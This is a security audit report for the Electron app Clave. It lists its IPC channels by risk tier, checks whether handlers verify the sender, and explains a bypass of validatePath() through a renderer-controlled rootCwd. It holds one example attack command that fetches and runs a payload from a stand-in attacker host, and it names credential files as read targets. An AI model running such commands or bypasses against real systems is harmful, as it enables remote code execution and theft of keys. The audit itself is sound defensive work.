# IPC Channel Inventory -- Clave Security Audit Phase 1

## Methodology

- **Authoritative source:** `src/preload/index.ts` (289 lines) -- the contextBridge exposition
- **Cross-reference:** Each handler file in `src/main/ipc-handlers/` and `src/main/notification-manager.ts` for implementation details
- **Tier criteria:** Based on the privileged operation the handler performs (not the channel name)
- **Total channels enumerated:** 104 renderer-to-main channels (100 invoke + 4 send)
- **Main-to-renderer push patterns:** 20 listener registrations (some dynamic per session/shell/agent ID)
- **Handler files analyzed:** 18 (17 in `ipc-handlers/` + `notification-manager.ts`)
- **Audit date:** 2026-05-03

## Channel Summary

| Category | Count | Risk Level |
|----------|-------|------------|
| T1 -- CRITICAL (process spawn / remote exec / arbitrary FS / OS handler) | 24 | Immediate RCE or arbitrary file access if renderer compromised |
| T2 -- HIGH (data read / config / sensitive access / network) | 52 | Data exposure, config tampering, credential access |
| T3 -- LOW (UI state / read-only info / bounded operations) | 28 | Minor info disclosure, UI manipulation |
| Main-to-Renderer push (not renderer-invocable) | 20 patterns | Not directly exploitable by renderer |
| **Total renderer-to-main** | **104** | |

---

## T1 -- CRITICAL: Process Spawn / Remote Exec / Arbitrary File Access / OS Handlers

These channels enable a compromised renderer to execute arbitrary code, access arbitrary files, or invoke OS-level handlers with renderer-controlled input.

| # | Channel | Handler File:Line | Privileged Operation | Input from Renderer | Validation |
|---|---------|-------------------|---------------------|---------------------|------------|
| 1 | `pty:spawn` | `pty-handlers.ts:6` | `ptyManager.spawn(cwd, options)` -- spawns a node-pty process (`/bin/zsh -l -c claude`) | `cwd: string, options: { initialCommand?, dangerousMode?, autoExecute? }` | NONE -- cwd and options passed directly to ptyManager |
| 2 | `pty:write` | `pty-handlers.ts:49` | `ptyManager.write(id, data)` -- writes arbitrary data to PTY stdin | `id: string, data: string` | NONE -- any string written to active PTY |
| 3 | `ssh:exec` | `ssh-handlers.ts:19` | `sshManager.exec(locationId, command)` -- executes arbitrary command on remote server | `locationId: string, command: string` | NONE -- command string passed directly to `client.exec()` |
| 4 | `ssh:open-shell` | `ssh-handlers.ts:23` | `sshManager.openShell(locationId, cwd)` -- opens interactive shell on remote server | `locationId: string, cwd?: string` | NONE -- opens full shell channel |
| 5 | `ssh:shell-write` | `ssh-handlers.ts:38` | `channel.write(data)` -- writes to SSH shell stdin | `shellId: string, data: string` | NONE -- any string written to active SSH shell |
| 6 | `ssh:connect` | `ssh-handlers.ts:7` | `sshManager.connect(locationId, config)` -- initiates SSH connection to remote host | `locationId: string` | Credentials loaded from locationManager (not renderer-controlled), but renderer chooses WHICH location |
| 7 | `shell:openExternal` | `shell-handlers.ts:5` | `shell.openExternal(url)` -- opens URL in system default handler | `url: string` | NONE -- any URL string passed to OS handler |
| 8 | `shell:openPath` | `shell-handlers.ts:31` | `shell.openPath(filePath)` -- opens file/directory with OS default application | `filePath: string` | NONE -- any path opened by OS |
| 9 | `shell:showItemInFolder` | `fs-handlers.ts:33` | `shell.showItemInFolder(fullPath)` -- reveals file in Finder | `fullPath: string` | NONE -- any path string |
| 10 | `clave:read-file` | `clave-file-handlers.ts:117` | `fs.readFileSync(absolutePath, 'utf-8')` -- reads any file on disk | `absolutePath: string, rootDir?: string` | NONE -- renderer provides absolute path, no path restriction |
| 11 | `clave:write-file` | `clave-file-handlers.ts:148` | `fs.writeFileSync(absolutePath, ...)` -- writes to any file on disk | `absolutePath: string, data: unknown, rootDir?: string` | NONE -- renderer provides absolute path, no path restriction |
| 12 | `clave:read-image` | `clave-file-handlers.ts:404` | `fs.readFileSync(absolutePath)` -- reads any file as binary, returns base64 | `absolutePath: string` | NONE -- renderer provides absolute path |
| 13 | `clave:file-exists` | `clave-file-handlers.ts:333` | `fs.existsSync(absolutePath)` -- probes filesystem for file existence | `absolutePath: string` | NONE -- path oracle for arbitrary paths |
| 14 | `clave:discover-files` | `clave-file-handlers.ts:222` | `fs.readdirSync()` + `fs.existsSync()` -- scans directory for .clave files | `folderPath: string` | NONE -- renderer controls folder to scan |
| 15 | `clave:discover-files-recursive` | `clave-file-handlers.ts:258` | Recursive `fs.readdirSync()` up to `maxDepth` levels deep | `rootDir: string, config: { maxDepth?, patterns?, exclude? }` | NONE -- renderer controls root directory and recursion depth |
| 16 | `clave:read-auto-discover` | `clave-file-handlers.ts:318` | `fs.readFileSync(filePath, 'utf-8')` + `JSON.parse()` | `filePath: string` | NONE -- renderer controls file path |
| 17 | `clave:watch-file` | `clave-file-handlers.ts:342` | `fs.watch(absolutePath)` -- sets up filesystem watcher on any path | `absolutePath: string` | NONE -- renderer controls watched path |
| 18 | `fs:write-file` | `fs-handlers.ts:24` via `file-manager.ts:139` | `fs.writeFile(resolved, content)` -- writes file content | `rootCwd: string, filePath: string, content: string` | `validatePath()` -- bypassable (see below) |
| 19 | `fs:create-file` | `fs-handlers.ts:27` via `file-manager.ts:144` | `fs.writeFile(resolved, '', { flag: 'wx' })` -- creates new file | `rootCwd: string, filePath: string` | `validatePath()` -- bypassable (see below) |
| 20 | `fs:create-directory` | `fs-handlers.ts:30` via `file-manager.ts:152` | `fs.mkdir(resolved, { recursive: true })` -- creates directory tree | `rootCwd: string, dirPath: string` | `validatePath()` -- bypassable (see below) |
| 21 | `location:install-plugin` | `location-handlers.ts:53` | `sshManager.exec(id, 'bash -lc "npm install -g ..."')` -- runs npm install on remote | `id: string` | Command is hardcoded, but triggers npm install -g on remote server |
| 22 | `location:test-connection` | `location-handlers.ts:24` | `sshManager.connect()` + `sshManager.exec()` reading `~/.openclaw/openclaw.json` | `id: string` | Reads sensitive config from remote server |
| 23 | `app:save-avatar` | `app-handlers.ts:158` | `fs.copyFileSync(sourcePath, destPath)` -- copies any file into userData | `sourcePath: string` | NONE -- renderer controls source path; can copy any readable file |
| 24 | `app:set-icon` | `app-handlers.ts:171` | `execFileSync('osascript', [...])` + `execFileSync(lsregister, [...])` -- runs OS processes | `icon: string` | Input validated against allowlist `['dark', 'light', 'claude']`, but handler runs `execFileSync` with attacker-inaccessible paths |

**T1 Total: 24 channels**

### T1 Analysis

**pty:spawn (channel 1):** A compromised renderer can spawn a new PTY session in any directory. The `initialCommand` option allows injecting arbitrary commands into the PTY immediately after spawn. Combined with `autoExecute: true`, the attacker's command executes without any user interaction. The spawned process runs with the user's full shell environment and privileges.

**pty:write (channel 2):** With access to a session ID (obtainable from `pty:list`), the renderer can write arbitrary keystrokes to any active PTY. This includes existing Claude Code sessions -- the attacker can type any command into the terminal, including commands that Claude Code would execute. Since PTY sessions run as interactive login shells, this is equivalent to local command execution.

**ssh:exec (channel 3):** The most dangerous remote channel. The renderer provides a raw command string that is passed directly to `client.exec()` on the SSH connection. Any command is executed on the remote server. An attacker who achieves XSS can run `curl attacker.com/payload | bash` on every connected remote machine. The only prerequisite is an active SSH connection (initiatable via `ssh:connect`).

**ssh:open-shell / ssh:shell-write (channels 4-5):** Opens an interactive shell on a remote server and allows writing arbitrary data to it. Combined, these provide the same capability as `ssh:exec` but via an interactive channel.

**ssh:connect (channel 6):** Initiates an SSH connection using credentials stored in locationManager. The renderer selects which location to connect to by ID. While credentials are not renderer-controlled, the renderer can connect to any configured location without user confirmation.

**shell:openExternal (channel 7):** Passes a renderer-controlled URL string directly to the OS's default URL handler. No URL scheme validation exists. This enables: `file:///` URLs to open local files, custom protocol handlers that may execute code, and `javascript:` URLs in some configurations. The Electron documentation specifically warns about unvalidated `openExternal` calls.

**shell:openPath (channel 8):** Opens any file or directory with the OS default application. A renderer-controlled path means an attacker could open a malicious `.app` bundle, a script file in an editor, or trigger any file-type association.

**clave:read-file / clave:write-file (channels 10-11):** Arbitrary file read and write with renderer-controlled absolute paths. No path restriction whatsoever. The renderer can read `/etc/passwd`, SSH keys at `~/.ssh/id_rsa`, browser cookies, or any file readable by the user. The write channel can overwrite arbitrary files including `.bashrc`, `.ssh/authorized_keys`, or application binaries.

**clave:read-image (channel 12):** Reads any file as binary and returns base64-encoded content. Despite the name suggesting image files, the handler reads any path. An attacker can exfiltrate binary files (private keys, encrypted databases, etc.) that `clave:read-file` would return as utf-8.

**fs:write-file / fs:create-file / fs:create-directory (channels 18-20):** These use `validatePath()` which checks `startsWith(rootCwd)`, but `rootCwd` is renderer-controlled. Setting `rootCwd='/'` makes the check a no-op, enabling arbitrary filesystem writes.

**location:install-plugin (channel 21):** While the npm install command is hardcoded, executing `npm install -g` on a remote server is a significant privileged operation. The package `@codika-io/clave-channel` is installed globally, and if the npm registry is compromised or a MITM exists, arbitrary code executes on the remote server.

**app:save-avatar (channel 23):** Copies any file readable by the user into the userData directory. The source path is fully renderer-controlled. An attacker can exfiltrate sensitive files by copying them to a known location, then reading them back via other channels.

---

## T2 -- HIGH: Data Read / Config Modification / Sensitive Access / Network

These channels enable data exfiltration, configuration tampering, or network operations that could leak sensitive information.

| # | Channel | Handler File:Line | Operation | Validation |
|---|---------|-------------------|-----------|------------|
| 1 | `fs:read-file` | `fs-handlers.ts:18` via `file-manager.ts:93` | Reads file content with `validatePath()` | `validatePath()` -- bypassable via rootCwd |
| 2 | `fs:read-dir` | `fs-handlers.ts:15` via `file-manager.ts:56` | Lists directory contents with `validatePath()` | `validatePath()` -- bypassable via rootCwd |
| 3 | `fs:stat` | `fs-handlers.ts:21` via `file-manager.ts:129` | Gets file metadata with `validatePath()` | `validatePath()` -- bypassable via rootCwd |
| 4 | `fs:list-files` | `fs-handlers.ts:14` via `file-manager.ts:40` | Lists all files in directory via fast-glob | NONE -- renderer controls cwd |
| 5 | `fs:watch` | `fs-handlers.ts:38` | Sets up recursive file watcher on renderer-controlled directory | NONE -- renderer controls cwd |
| 6 | `claude-history:load-sessions` | `claude-history-handlers.ts:24` | Loads session list for a project from `~/.claude/projects/` | `assertInsideProjectsRoot()` -- validates against CLAUDE_PROJECTS_ROOT |
| 7 | `claude-history:load-messages` | `claude-history-handlers.ts:29` | Reads JSONL session transcript from `~/.claude/projects/` | `assertInsideProjectsRoot()` -- validates against CLAUDE_PROJECTS_ROOT |
| 8 | `claude-history:search` | `claude-history-handlers.ts:34` | Searches across all Claude session transcripts | NONE on search scope -- searches all projects |
| 9 | `session:save-discussion` | `session-export-handlers.ts:189` | Reads JSONL transcript, shows save dialog, writes to user-chosen path | Dialog-gated for destination; reads from `~/.claude/projects/` or remote SFTP |
| 10 | `session:save-plan` | `session-export-handlers.ts:260` | Reads plan file from transcript, shows save dialog, writes to user-chosen path | Dialog-gated for destination; reads plan path from JSONL content |
| 11 | `git:stage` | `git-handlers.ts:12` | `git.add()` -- stages files in renderer-controlled repo | NONE -- renderer controls cwd and file paths |
| 12 | `git:unstage` | `git-handlers.ts:13` | `git.reset()` -- unstages files | NONE -- renderer controls cwd and files |
| 13 | `git:commit` | `git-handlers.ts:16` | `git.commit()` -- creates commit with renderer-controlled message | NONE -- renderer controls cwd and message |
| 14 | `git:push` | `git-handlers.ts:19` | `git.push()` -- pushes to remote | NONE -- renderer controls cwd |
| 15 | `git:pull` | `git-handlers.ts:20` | `git.pull()` -- pulls from remote | NONE -- renderer controls cwd and strategy |
| 16 | `git:discard` | `git-handlers.ts:25` | `git.checkout() / git.clean()` -- discards changes to files | NONE -- renderer controls which files are discarded |
| 17 | `git:fetch` | `git-handlers.ts:9` | `git.fetch()` -- fetches from remote | NONE -- renderer controls cwd |
| 18 | `git:diff` | `git-handlers.ts:30` | `git.diff()` -- reads diff content | NONE -- renderer controls cwd and filePath |
| 19 | `git:magic-sync` | `git-handlers.ts:53` | Pull + stage + commit + push across multiple repos | NONE -- renderer controls repoPaths array |
| 20 | `git:magic-pull` | `git-handlers.ts:58` | Fetch + pull across multiple repos | NONE -- renderer controls repoPaths array |
| 21 | `git:generate-commit-message` | `git-handlers.ts:50` | Spawns `claude` CLI process to generate commit message | NONE -- renderer controls cwd; spawns external process |
| 22 | `git:summarize-push` | `git-handlers.ts:66` | Spawns `claude` CLI process to summarize push | NONE -- renderer controls cwd, commitMessages, diffStats |
| 23 | `sftp:read-dir` | `ssh-handlers.ts:53` | `sftp.readdir()` -- lists remote directory | NONE -- renderer controls dirPath |
| 24 | `sftp:read-file` | `ssh-handlers.ts:68` | `sftp.createReadStream()` -- reads remote file | NONE -- renderer controls filePath |
| 25 | `sftp:stat` | `ssh-handlers.ts:79` | `sftp.stat()` -- stats remote file | NONE -- renderer controls filePath |
| 26 | `location:add` | `location-handlers.ts:10` | `locationManager.addLocation()` -- stores new SSH location with optional password | NONE -- renderer provides full location config including host/user |
| 27 | `location:update` | `location-handlers.ts:14` | `locationManager.updateLocation()` -- modifies stored location | NONE -- renderer controls update fields |
| 28 | `location:remove` | `location-handlers.ts:18` | Disconnects SSH/OpenClaw and removes location | NONE -- renderer controls which location |
| 29 | `agent:connect` | `agent-handlers.ts:26` | `openclawClient.connect()` -- opens WebSocket to `ws://host:port` | NONE -- connects to location's OpenClaw gateway |
| 30 | `agent:send` | `agent-handlers.ts:45` | `openclawClient.sendToAgent()` -- sends content to remote agent | NONE -- renderer controls agentId, locationId, content |
| 31 | `board:save` | `board-handlers.ts:6` | `boardManager.save(data)` -- writes board data to userData JSON | NONE -- renderer provides entire data object |
| 32 | `journal:save` | `journal-handlers.ts:20` | `journalManager.save(data)` -- writes journal to userData JSON | `isValidJournalData()` -- checks shape + 1MB size limit |
| 33 | `journal:archive` | `journal-handlers.ts:37` | `journalManager.archive(data)` -- writes journal archive | `isValidJournalData()` -- checks shape |
| 34 | `journal:summarize` | `journal-handlers.ts:33` | `summarizeSession()` -- invokes Claude CLI to summarize session | NONE on input -- calls external process |
| 35 | `templates:save` | `template-handlers.ts:6` | `templateManager.save(data)` -- writes templates to userData JSON | NONE -- renderer provides entire data object |
| 36 | `preferences:set` | `clave-file-handlers.ts:413` | `preferencesManager.set(key, value)` -- writes to preferences JSON | NONE -- renderer controls key and value |
| 37 | `updater:install` | `updater-handlers.ts:5` | `installUpdate()` -- triggers app restart with pending update | NONE -- no args |
| 38 | `updater:start-download` | `updater-handlers.ts:6` | `startDownload()` -- begins downloading update from GitHub Releases | NONE -- no args |
| 39 | `notification:show` | `notification-manager.ts:4` | `new Notification(options)` -- shows OS notification | NONE -- renderer controls title and body text |
| 40 | `dialog:saveFile` | `clave-file-handlers.ts:383` | `dialog.showSaveDialog()` -- shows save dialog | Dialog is user-gated but renderer controls defaultPath and filters |
| 41 | `net:check-port` | `shell-handlers.ts:9` | `net.createConnection()` -- probes localhost port | NONE -- renderer controls port number |
| 42 | `git:check-ignored` | `git-handlers.ts:6` | `git.checkIgnore()` -- checks gitignore for paths | NONE -- renderer controls cwd and paths |
| 43 | `git:status` | `git-handlers.ts:10` | `git.status()` -- reads repo status | NONE -- renderer controls cwd |
| 44 | `git:discover-repos` | `git-handlers.ts:11` | `gitManager.discoverRepos()` -- scans for git repos | NONE -- renderer controls cwd |
| 45 | `git:log` | `git-handlers.ts:35` | `git.log()` -- reads commit history | NONE -- renderer controls cwd |
| 46 | `git:outgoing-commits` | `git-handlers.ts:38` | Reads outgoing commits | NONE -- renderer controls cwd |
| 47 | `git:incoming-commits` | `git-handlers.ts:41` | Reads incoming commits | NONE -- renderer controls cwd |
| 48 | `git:commit-files` | `git-handlers.ts:44` | `git.show()` -- reads commit file list | NONE -- renderer controls cwd and hash |
| 49 | `git:commit-diff` | `git-handlers.ts:47` | `git.diff()` -- reads specific commit diff | NONE -- renderer controls cwd, hash, filePath |
| 50 | `git:journey` | `git-handlers.ts:63` | Reads push group history | NONE -- renderer controls cwd |
| 51 | `ssh:disconnect` | `ssh-handlers.ts:14` | `sshManager.disconnect()` -- closes SSH connection | NONE -- renderer controls locationId |
| 52 | `ssh:shell-close` | `ssh-handlers.ts:48` | `sshManager.closeShell()` -- closes SSH shell | NONE -- renderer controls shellId |

**T2 Total: 52 channels**

---

## T3 -- LOW: UI State / Read-Only Info / Bounded Operations

These channels return non-sensitive information, manage UI state, or perform operations bounded to safe domains.

| # | Channel | Handler File:Line | Operation |
|---|---------|-------------------|-----------|
| 1 | `pty:kill` | `pty-handlers.ts:77` | Kills a PTY session by ID |
| 2 | `pty:list` | `pty-handlers.ts:81` | Lists active PTY sessions (IDs, cwds, alive status) |
| 3 | `pty:resize` | `pty-handlers.ts:73` | Resizes PTY terminal dimensions |
| 4 | `ssh:shell-resize` | `ssh-handlers.ts:43` | Resizes SSH shell dimensions |
| 5 | `board:load` | `board-handlers.ts:5` | Reads board data from userData JSON |
| 6 | `journal:load` | `journal-handlers.ts:18` | Reads current journal from userData JSON |
| 7 | `journal:list-archives` | `journal-handlers.ts:42` | Lists archived journal dates |
| 8 | `journal:load-archive` | `journal-handlers.ts:44` | Reads archived journal by date (validated: `YYYY-MM-DD` regex) |
| 9 | `templates:load` | `template-handlers.ts:5` | Reads templates from userData JSON |
| 10 | `templates:validate` | `template-handlers.ts:7` | Validates a template object structure |
| 11 | `usage:get-stats` | `usage-handlers.ts:5` | Returns usage statistics |
| 12 | `claude-history:list-projects` | `claude-history-handlers.ts:20` | Lists project names from `~/.claude/projects/` |
| 13 | `location:list` | `location-handlers.ts:8` | Lists configured locations (no credentials returned) |
| 14 | `agent:list` | `agent-handlers.ts:18` | Requests agent list from OpenClaw |
| 15 | `agent:disconnect` | `agent-handlers.ts:33` | Disconnects from OpenClaw |
| 16 | `agent:sessions` | `agent-handlers.ts:37` | Requests session list from OpenClaw |
| 17 | `agent:chat-history` | `agent-handlers.ts:41` | Reads chat history from OpenClaw |
| 18 | `dialog:openFolder` | `shell-handlers.ts:35` | Shows native folder picker dialog |
| 19 | `app:get-username` | `app-handlers.ts:142` | Returns OS username |
| 20 | `app:get-version` | `app-handlers.ts:201` | Returns app version string |
| 21 | `app:get-downloads-path` | `clave-file-handlers.ts:400` | Returns Downloads folder path |
| 22 | `app:get-user-data-path` | `clave-file-handlers.ts:401` | Returns Electron userData path |
| 23 | `updater:cancel-download` | `updater-handlers.ts:7` | Cancels in-progress download |
| 24 | `clave:unwatch-file` | `clave-file-handlers.ts:376` | Stops watching a file |
| 25 | `fs:unwatch` | `fs-handlers.ts:84` | Stops filesystem watcher |
| 26 | `preferences:get` | `clave-file-handlers.ts:409` | Reads a preference key |
| 27 | `inventory:get` | `inventory-handlers.ts:20` | Reads Claude config inventory for a directory (validated: cwd type check) |
| 28 | `inventory:invalidate` | `inventory-handlers.ts:28` | Clears inventory cache |

**T3 Total: 28 channels**

### Tier Count Reconciliation

| Tier | Count |
|------|-------|
| T1 | 24 |
| T2 | 52 |
| T3 | 28 |
| **Total** | **104** |

This matches the 104 renderer-to-main channels enumerated from the preload source (100 invoke + 4 send).

---

## Main-to-Renderer Push Channels

These channels are NOT renderer-invocable. The main process pushes data to the renderer via `win.webContents.send()` or `event.sender.send()`. The renderer subscribes via `createIpcListener()`.

| # | Channel Pattern | Source File | Data Pushed |
|---|-----------------|------------|-------------|
| P1 | `pty:data:${id}` | `pty-handlers.ts:19` | PTY stdout data (string) -- per session |
| P2 | `pty:exit:${id}` | `pty-handlers.ts:27` | PTY exit code (number) -- per session |
| P3 | `session:auto-title:${sessionId}` | `title-generator.ts` (via pty-handlers) | Auto-generated session title (string) |
| P4 | `session:plan-detected:${sessionId}` | Session status manager | Plan file path (string) |
| P5 | `cc-status:update:${sessionId}` | `session-status-manager.ts` | Claude Code runtime status object |
| P6 | `session:clear-detected:${sessionId}` | `title-generator.ts` | Clear command detected signal |
| P7 | `updater:update-available` | `auto-updater.ts` | Version string |
| P8 | `updater:update-downloaded` | `auto-updater.ts` | Version string |
| P9 | `updater:download-progress` | `auto-updater.ts` | Progress { percent, bytesPerSecond, transferred, total } |
| P10 | `updater:download-error` | `auto-updater.ts` | Error message string |
| P11 | `fs:changed` | `fs-handlers.ts:65` | cwd, changedDirs[] |
| P12 | `git:magic-sync-progress` | `git-handlers.ts:55` | repoPath, step string |
| P13 | `git:magic-pull-progress` | `git-handlers.ts:60` | repoPath, step string |
| P14 | `notification:clicked` | `notification-manager.ts:31` | sessionId string |
| P15 | `ssh:shell-data:${shellId}` | `ssh-handlers.ts:28` | SSH shell stdout data (string) |
| P16 | `ssh:shell-exit:${shellId}` | `ssh-handlers.ts:32` | SSH shell exit code (number) |
| P17 | `ssh:connection-closed` | `ssh-handlers.ts:96` | locationId string |
| P18 | `agent:on-message:${agentId}` | `agent-handlers.ts:11` | Agent message object |
| P19 | `agent:agents-updated` | `agent-handlers.ts:15` | locationId, agents array |
| P20 | `clave:file-changed` | `clave-file-handlers.ts:357` | filePath string |

**Push Channel Total: 20 distinct patterns** (6 are dynamic per-session/shell/agent ID)

---

## Sender Verification Assessment (IPC-03)

### Finding: 0/18 Handler Files Validate Sender Identity

No IPC handler file in Clave validates the identity of the sender. The `event` parameter is either:
- Named `_event` (explicitly unused) -- the dominant pattern across all handler files
- Used only to get the BrowserWindow via `BrowserWindow.fromWebContents(event.sender)` for dialog positioning or window operations
- Used for `event.sender.id` to key per-window watchers (not identity validation)
- Used for `event.sender.send()` to push progress updates back (not identity validation)

### Detailed Assessment

| Handler File | event.sender Usage | Identity Validation? | What It Does Instead |
|-------------|-------------------|---------------------|---------------------|
| `pty-handlers.ts` | `BrowserWindow.fromWebContents(_event.sender)` (line 8) | NO | Gets parent window for `webContents.send()` of PTY data |
| `ssh-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `shell-handlers.ts` | `BrowserWindow.fromWebContents(_event.sender)` (line 36) | NO | Gets parent window for dialog positioning |
| `clave-file-handlers.ts` | `BrowserWindow.fromWebContents(_event.sender)` (lines 345, 389) | NO | Gets parent window for file watchers and dialog positioning |
| `fs-handlers.ts` | `_event.sender.id` (line 42, 86) | NO | Keys file watcher by webContents ID (for cleanup, not identity) |
| `git-handlers.ts` | `event.sender.send()` (lines 55, 60) | NO | Sends progress events back to requester (not identity check) |
| `location-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `agent-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `app-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `claude-history-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `session-export-handlers.ts` | `BrowserWindow.fromWebContents(_event.sender)` (lines 198, 269) | NO | Gets parent window for dialog positioning |
| `board-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `template-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `journal-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `updater-handlers.ts` | No `event` parameter at all (bare `() =>`) | NO | (nothing) |
| `usage-handlers.ts` | No `event` parameter at all (bare `() =>`) | NO | (nothing) |
| `inventory-handlers.ts` | `_event` -- unused in all handlers | NO | (nothing) |
| `notification-manager.ts` | `BrowserWindow.fromWebContents(event.sender)` (line 12) + `event.sender.send()` (line 31) | NO | Gets window for focus check; sends click notification back |

### Files With No event.sender Usage At All

The following files use `_event` (prefixed with underscore to signal it is intentionally unused) or omit the parameter entirely:

- `ssh-handlers.ts` -- all 11 handlers use `_event`
- `location-handlers.ts` -- all 6 handlers use `_event`
- `agent-handlers.ts` -- all 6 handlers use `_event`
- `app-handlers.ts` -- all 4 handlers use `_event`
- `claude-history-handlers.ts` -- all 4 handlers use `_event`
- `board-handlers.ts` -- all 2 handlers use `_event`
- `template-handlers.ts` -- all 3 handlers use `_event`
- `journal-handlers.ts` -- all 6 handlers use `_event`
- `inventory-handlers.ts` -- all 2 handlers use `_event`
- `updater-handlers.ts` -- 3 handlers omit event parameter entirely
- `usage-handlers.ts` -- 1 handler omits event parameter entirely

### Electron Recommendation vs Clave Practice

**Electron Security Tutorial, Checklist Item 16:**

> "By default, IPC messages can be sent from any frame, including iframes in sandboxed processes. [...] we strongly recommend that you validate the sender of all IPC messages. [...] At a bare minimum, handlers should check the `event.senderFrame.url` to ensure the message came from the expected frame."
> -- [Electron Security Tutorial: Validate the sender of all IPC messages](https://www.electronjs.org/docs/latest/tutorial/security#16-validate-the-sender-of-all-ipc-messages)

Electron provides two mechanisms for sender validation:
1. `event.senderFrame.url` -- check that the message originates from the expected URL
2. `event.sender` (`WebContents`) -- compare against a known allowlist of webContents IDs

**Clave practice:** Zero handlers perform either check. The `event` parameter is used exclusively for BrowserWindow lookup (dialog positioning) or progress event forwarding.

### Impact Assessment

**Current architecture mitigations:**
- Clave uses a single BrowserWindow, so there is nominally only one webContents that can send IPC messages
- `contextIsolation: true` prevents the renderer from directly tampering with the preload

**Defense-in-depth gaps:**
- If DevTools are opened in a production build (no check found to prevent this), any JavaScript executed in DevTools can invoke all 104 IPC channels
- If `<webview>` tags are introduced, or `window.open()` creates additional windows/frames, any new webContents can invoke all handlers
- No allowlist of "this is our main window's webContents.id" exists anywhere in the codebase
- A single BrowserWindow architecture does not guarantee a single webContents -- iframes within the renderer page could also send IPC messages

---

## validatePath() Coverage Gap

### How validatePath() Works

```typescript
// src/main/file-manager.ts:31-37
function validatePath(rootCwd: string, requestedPath: string): string {
  const resolved = path.resolve(rootCwd, requestedPath)
  if (!resolved.startsWith(rootCwd)) {
    throw new Error('Path traversal detected')
  }
  return resolved
}
```

The function:
1. Resolves the `requestedPath` relative to `rootCwd` using `path.resolve()`
2. Checks that the resolved path `startsWith(rootCwd)`
3. If the check fails, throws "Path traversal detected"
4. If the check passes, returns the resolved absolute path

### The rootCwd Flaw

**Critical issue:** Both `rootCwd` and `requestedPath` come from the renderer. The `rootCwd` parameter is passed directly from the preload's `ipcRenderer.invoke()` call -- the renderer specifies it as the first argument.

An attacker can bypass `validatePath()` by:
1. Setting `rootCwd = '/'` -- every resolved path will `startsWith('/')`, making the check always pass
2. Setting `rootCwd = '/Users'` -- any path under `/Users/` passes
3. Setting `rootCwd` to any ancestor directory of the target file

This makes `validatePath()` a **no-op** against a compromised renderer. The function only protects against accidental path traversal (e.g., `../../../etc/passwd` relative to a specific project directory), not against a malicious renderer that controls both parameters.

### Coverage Matrix

| Handler | Channel | Uses validatePath()? | Accepts Renderer Absolute Paths? | Net Protection |
|---------|---------|---------------------|--------------------------------|----------------|
| `fileManager.readDir` | `fs:read-dir` | YES (line 57) | YES -- rootCwd from renderer | **NONE** -- rootCwd is renderer-controlled |
| `fileManager.readFile` | `fs:read-file` | YES (line 94) | YES -- rootCwd from renderer | **NONE** -- rootCwd is renderer-controlled |
| `fileManager.stat` | `fs:stat` | YES (line 130) | YES -- rootCwd from renderer | **NONE** -- rootCwd is renderer-controlled |
| `fileManager.writeFile` | `fs:write-file` | YES (line 140) | YES -- rootCwd from renderer | **NONE** -- rootCwd is renderer-controlled |
| `fileManager.createFile` | `fs:create-file` | YES (line 145) | YES -- rootCwd from renderer | **NONE** -- rootCwd is renderer-controlled |
| `fileManager.createDirectory` | `fs:create-directory` | YES (line 153) | YES -- rootCwd from renderer | **NONE** -- rootCwd is renderer-controlled |
| `fileManager.listFiles` | `fs:list-files` | NO | YES -- cwd from renderer | **NONE** -- direct fast-glob with renderer cwd |
| `clave-file-handlers.ts` (read-file) | `clave:read-file` | NO | YES -- absolutePath from renderer | **NONE** -- renderer provides full path |
| `clave-file-handlers.ts` (write-file) | `clave:write-file` | NO | YES -- absolutePath from renderer | **NONE** -- renderer provides full path |
| `clave-file-handlers.ts` (read-image) | `clave:read-image` | NO | YES -- absolutePath from renderer | **NONE** -- renderer provides full path |
| `clave-file-handlers.ts` (file-exists) | `clave:file-exists` | NO | YES -- absolutePath from renderer | **NONE** -- renderer provides full path |
| `clave-file-handlers.ts` (discover) | `clave:discover-files` | NO | YES -- folderPath from renderer | **NONE** -- renderer provides full path |
| `clave-file-handlers.ts` (discover-recursive) | `clave:discover-files-recursive` | NO | YES -- rootDir from renderer | **NONE** -- renderer provides full path |
| `clave-file-handlers.ts` (read-auto-discover) | `clave:read-auto-discover` | NO | YES -- filePath from renderer | **NONE** -- renderer provides full path |
| `claude-history-handlers.ts` (load-sessions) | `claude-history:load-sessions` | NO -- uses `assertInsideProjectsRoot()` | YES -- projectId from renderer | **Effective** -- validates against hardcoded `~/.claude/projects/` |
| `claude-history-handlers.ts` (load-messages) | `claude-history:load-messages` | NO -- uses `assertInsideProjectsRoot()` | YES -- sourcePath from renderer | **Effective** -- validates against hardcoded `~/.claude/projects/` |
| `app-handlers.ts` (save-avatar) | `app:save-avatar` | NO | YES -- sourcePath from renderer | **NONE** -- renderer controls source file |

### Effective vs Ineffective Validation

**Effective validation (1 handler file):**
- `claude-history-handlers.ts`: Uses `assertInsideProjectsRoot()` which validates against a hardcoded root (`CLAUDE_PROJECTS_ROOT = join(homedir(), '.claude', 'projects')`). This is NOT renderer-controllable. Paths outside `~/.claude/projects/` are rejected.

**Ineffective validation (1 handler file):**
- `file-manager.ts` (`fs:*` handlers): Uses `validatePath(rootCwd, requestedPath)` where `rootCwd` comes from the renderer. The validation parameter is attacker-controlled.

**No validation (all other handler files):**
- `clave-file-handlers.ts`: Accepts absolute paths directly with no restriction
- `ssh-handlers.ts`: Commands and paths passed through to SSH
- `shell-handlers.ts`: URLs and paths passed through to OS handlers
- `pty-handlers.ts`: cwd and data passed through to PTY
- `app-handlers.ts`: Source path for avatar copy has no restriction

### Effective Validation Summary

| Validation Pattern | Handler Files Using It | Effective Against Compromised Renderer? |
|-------------------|----------------------|----------------------------------------|
| `validatePath(rootCwd, path)` | `file-manager.ts` (6 fs:* channels) | NO -- rootCwd from renderer |
| `assertInsideProjectsRoot(path)` | `claude-history-handlers.ts` (2 channels) | YES -- hardcoded root |
| `isValidJournalData(data)` + size limit | `journal-handlers.ts` (2 channels) | Partially -- validates shape, limits size, but does not restrict content |
| `VALID_ICONS.includes(icon)` | `app-handlers.ts` (1 channel: `app:set-icon`) | YES -- allowlist of 3 values |
| `typeof cwd !== 'string'` type check | `inventory-handlers.ts` (1 channel) | Partially -- type check only, no path restriction |
